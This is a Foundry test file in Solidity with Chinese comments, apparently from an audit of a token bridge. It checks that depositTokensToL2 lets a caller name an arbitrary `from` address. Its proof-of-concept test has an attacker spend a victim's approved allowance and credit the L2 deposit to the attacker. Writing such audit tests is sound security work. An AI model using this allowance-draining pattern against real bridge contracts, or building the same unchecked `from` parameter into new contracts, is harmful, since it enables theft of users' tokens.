// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Vm } from "forge-std/Vm.sol";

import { BridgeFixture } from "./base/BridgeFixture.t.sol";

/// @title I7 — 入金的 `from` 必须是真实出资方（msg.sender 或经其显式授权的地址）
/// @notice `depositTokensToL2(from, l2Recipient, amount)` 的 `from` 由调用者任意指定，
///         合约侧唯一约束是 `from` 对 bridge 的余额与 allowance。
///         普通用户只要做过一次 approve，其额度就可被第三方消费，且铸币归属可与出资方解耦。
contract I7DepositCallerBinding is BridgeFixture {
    uint256 internal constant VICTIM_ALLOWANCE = 100e18;

    // ---------------------------------------------------------------------
    // 正向断言：期望成立
    // ---------------------------------------------------------------------

    /// @dev 期望：调用者不能替他人发起入金。
    function test_I7_holds_fromMustEqualMsgSender() public {
        _armVictim();

        vm.prank(attacker);
        vm.expectRevert();
        tokenBridge.depositTokensToL2(victim, attacker, VICTIM_ALLOWANCE);
    }

    // ---------------------------------------------------------------------
    // 证伪
    // ---------------------------------------------------------------------

    /// @dev 复现：攻击者消费受害者额度，铸币归属自己；受害者余额下降，攻击者零成本。
    function test_I7_poc_thirdPartySpendsVictimAllowance() public {
        _armVictim();
        uint256 victimBefore = token.balanceOf(victim);

        vm.recordLogs();
        vm.prank(attacker);
        tokenBridge.depositTokensToL2(victim, attacker, VICTIM_ALLOWANCE);
        Vm.Log[] memory depositLogs = _depositLogs(vm.getRecordedLogs());

        _recordDeposit(VICTIM_ALLOWANCE);

        assertEq(token.balanceOf(victim), victimBefore - VICTIM_ALLOWANCE, "victim paid");
        assertEq(token.balanceOf(attacker), 0, "attacker paid nothing");
        assertEq(token.balanceOf(address(vault)), VICTIM_ALLOWANCE, "funds locked under attacker's credit");

        assertEq(depositLogs.length, 1, "Deposit emitted");
        // from 与 to 解耦：出资方是 victim，L2 收款方是 attacker
        (address from, address to, uint256 amount) = abi.decode(depositLogs[0].data, (address, address, uint256));
        assertEq(from, victim, "from = victim");
        assertEq(to, attacker, "l2Recipient = attacker");
        assertEq(amount, VICTIM_ALLOWANCE);
    }

    // ---------------------------------------------------------------------
    // helpers
    // ---------------------------------------------------------------------

    /// @dev 受害者只做过一次常规 approve（常见钱包 UX）
    function _armVictim() internal {
        deal(address(token), victim, VICTIM_ALLOWANCE);
        vm.prank(victim);
        token.approve(address(tokenBridge), VICTIM_ALLOWANCE);
        assertEq(token.allowance(victim, address(tokenBridge)), VICTIM_ALLOWANCE);
    }
}
